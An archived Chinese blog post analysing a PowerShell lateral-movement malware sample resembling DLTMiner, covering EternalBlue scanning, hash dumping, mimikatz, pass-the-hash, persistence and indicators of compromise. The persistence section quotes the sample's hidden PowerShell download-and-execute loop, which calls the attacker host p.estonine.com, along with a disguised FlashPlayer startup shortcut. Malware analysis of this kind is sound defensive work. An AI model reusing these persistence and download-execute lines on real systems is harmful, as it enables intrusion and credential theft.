---
title: powershell横向渗透样本分析
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/powershell%E6%A8%AA%E5%90%91%E6%B8%97%E9%80%8F%E6%A0%B7%E6%9C%AC%E5%88%86%E6%9E%90.html
published_at: '2021-03-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Windows
- 恶意样本分析
summary: 前段时间收到一份样本 类似于DLTMiner活动攻击留下的样本，这份样本与2019年DLTMiner及其相似,同时也与近期的exchange服务器相关 同时 Kyle Hanslovan在推文发布一张图，图中有powershell执行代码调用执行url地址的字符串
  http[:]//p。estonine。com/p?e...
license: 版权归原作者所有
content_hash: sha256:ee985419e9ff298e20e680eb33c7a452dbf54796d8700d48108fcf1748c5d80d
---

> **原文标题**：powershell横向渗透样本分析
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/powershell%E6%A8%AA%E5%90%91%E6%B8%97%E9%80%8F%E6%A0%B7%E6%9C%AC%E5%88%86%E6%9E%90.html>
> **发布日期**：2021-03-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/IMG_20210309_193244.jpg)

### 1.起源

前段时间收到一份样本 类似于**DLTMiner**活动攻击留下的样本，这份样本与2019年**DLTMiner**及其相似,同时也与近期的**exchange**服务器相关

同时 Kyle Hanslovan在推文发布一张图，图中有powershell执行代码调用执行url地址的字符串

![1](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-1.jpg)

http[:]//p。estonine。com/p?e

调用执行的依旧为powershell的代码

![2](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-2.png)

### 2.powershell混淆

解码powershell的混淆,去掉 IEX 或 Invoke-Expression

![3](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-3.png)

![4](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-4.png)

![5](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-5.png)

#### 解码后

解出多次混淆后，下图为最后完整的代码

![6](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-6.png)

这里重点内容为 下载执行update。png的内容

![7](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-7.png)

#### updata-png

而update。png内容如下

![8](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-8.png)

![9](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-9.png)

解码混淆两三次后如下图所示

![10](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-10.png)

下面重点开始讲这部分的脚本的功能。

### 3.update-png的功能

#### 3.1.永恒之蓝

加入了开源脚本的powershell exp

![10](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-10.png)

#### 3.2永恒之蓝扫描

加入了开源脚本ms17-010scanner.cs

![11](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-11.png)

#### 3.3 目标选择

随机生成用于定位的IP地址，并在特定端口号上进行端口扫描以侦听服务，例如445 / TCP（SMB），1433 / TCP（MS-SQL服务器）或65529 / TCP（先前已被该威胁参与者破坏的计算机）。

脚本从远程计算机获得响应后，它将探测EternalBlue SMB漏洞的IP地址，或对MS-SQL服务执行暴力攻击，以试图破坏计算机。带有此侦听端口的计算机在65529 / TCP上打开，之前，该计算机或其他威胁因素已使用类似的脚本破坏了该计算机

![12](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-12.png)

#### 3.4powerDump

使用powershell dump 从注册表中读取哈希值来执行哈希转储

![13](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-13.png)

#### 3.5mimikatz

加入了开源脚本 将单文件载入mimikaze.DLL到powershell的内存中运行，分别为32位和64位的dll

![14](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-14.png)

![15](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-15.png)

32bit - D58A41A393F4B9A406226689F29C7017CA20F788

64bit - FA8E53CB3497CBF81CFEE0DDBF171DE98B83211D

![16](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-16.png)

![17](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-17.png)

获取信息

![24](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-24.png)

#### 3.6TheHash

加入了开源脚本Invoke-TheHash包含用于执行传递哈希WMI和SMB任务的PowerShell函数

![18](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-18.png)

执行psexec

![23](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-23.png)

#### 3.7 RDP爆破

脚本内嵌用户名字典和hash表和明文密码表
用户列表：

```
administrator
admin
```

![19](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-19.png)

#### 3.8 权限维持

创建计划任务和防火墙 添加转发策略

上传文件到:

```
C:\Users\<Name>\AppData\Roaming\sign.txt 内容0:

C:\Users\<Name>\AppData\Roaming\flashplayer.tmp 内容:try{(new ActiveXObject("WScript.Shell")).Run("powershell -w hidden -ep bypass -c while($True){try{IEX (New-Object Net.WebClient).downloadstring('http://p.estonine.com/low?ipc')}catch{Sleep -m 2500000}}",0,false);}catch(e){}

C:\Users\<Name>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\FlashPlayer.lnk 快捷方式指向的目标:C:\Windows\system32\wscript.exe //e:javascript "%appdata%\flashplayer.tmp"
```

![21](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-21.png)

![22](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-22.png)

### 4.执行过程

![25](https://demonsec666.oss-cn-qingdao.aliyuncs.com/20210309-25.png)

```
while(true)循环执行:
    1.线程休眠200秒
    2.创建名为Global\PSexec的互斥锁
    3.获取第一张网卡的MAC地址
    4.获取杀毒软件
    5.如果存在杀毒 (条件判断)
        True:$av变量为将杀毒名称以:<name>|<name>的格式拼接在一起，例如:Windows Defender|360安全卫士|
        False:$av变量为空

    6.拼接url格式:http://p.estonine.com/getnew.php?ver=2020&mac=<网卡mac地址>&re=&pid=<当前进程pid>&av=<杀毒名称>&ver=<系统版本>&bit=<系统位数>
    7.从url请求对应的内容读取内容后将##替换为空base64解码执行下载的内容
    8.调用localscan函数检查本地和内网445端口判断是否开启
    9.调用localscan函数检查本地和内网65353端口判断是否开启
    10.$Bserver数组不存在该IP调用copyrun函数
        调用Invoke-SMBC函数hash传递攻击
        传递成功:调用Invoke-SE函数hash传递攻击执行开启防火墙和设置计划任务，和上传文件到指定路径(如果源路径存在该文件则删除)

      创建计划任务和防火墙 添加转发策略
      文件上传

        传递失败:
    11.MS17010扫描攻击
    12.休眠100秒
```

### 5.IOC

此脚本结合了多种开源的powershell脚本形成了此内网横向渗透的工具集

```
Main object - "update.png"

 URL http://188.166.162.201/update.png
 MD5 4dd2c9bfd0fc3ee162980af37ce1d2ec

DNS requests

 DOMAIN p.estonine.com
 DOMAIN api.ipify.org

Connections

 IP 188.166.162.7
 IP 188.166.162.201
 IP 188.166.162.2
 IP 188.166.162.3
 ..........
```

链接：

<https://app.any.run/tasks/91d52b22-d87f-4a7e-bd3a-22c48525df6d/>

<https://422926799.github.io/posts/855d1ef5.html>

<https://github.com/tevora-threat/eternal_blue_powershell/blob/master/EternalBlue.ps1>

<https://github.com/vletoux/pingcastle/blob/master/Scanners/ms17_010scanner.cs>

<https://news.sophos.com/en-us/2019/10/01/lemon_duck-powershell-malware-cryptojacks-enterprise-networks/>

<https://github.com/EmpireProject/Empire/blob/master/data/module_source/credentials/Invoke-PowerDump.ps1>

<https://gist.githubusercontent.com/DShankle/825a976504df012d7ce465f10eaaa728/raw/603c3de11c264c0aa94e03980b8ac12bc6cda29c/gistfile1.txt>

<https://raw.githubusercontent.com/Kevin-Robertson/Invoke-TheHash/master/Invoke-SMBClient.ps1>
